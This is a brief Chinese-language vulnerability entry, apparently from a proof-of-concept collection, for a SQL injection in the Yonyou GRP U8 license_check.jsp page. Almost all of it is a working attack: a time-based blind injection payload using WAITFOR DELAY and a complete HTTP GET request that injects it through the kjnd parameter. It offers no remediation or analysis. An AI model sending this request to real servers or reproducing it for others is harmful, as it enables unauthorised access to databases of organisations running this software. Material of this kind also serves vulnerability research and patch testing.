
## 用友 GRP U8 license_check.jsp 存在SQL注入

## sql注入payload
```
';WAITFOR DELAY '0:0:5'-- q
```

## poc
```

GET /u8qx/license_check.jsp?kjnd=1%27;WAITFOR%20DELAY%20%270:0:5%27-- HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36
Connection: close
```

![](images/2buuI640?wx_fmt=png&wxfrom=13)
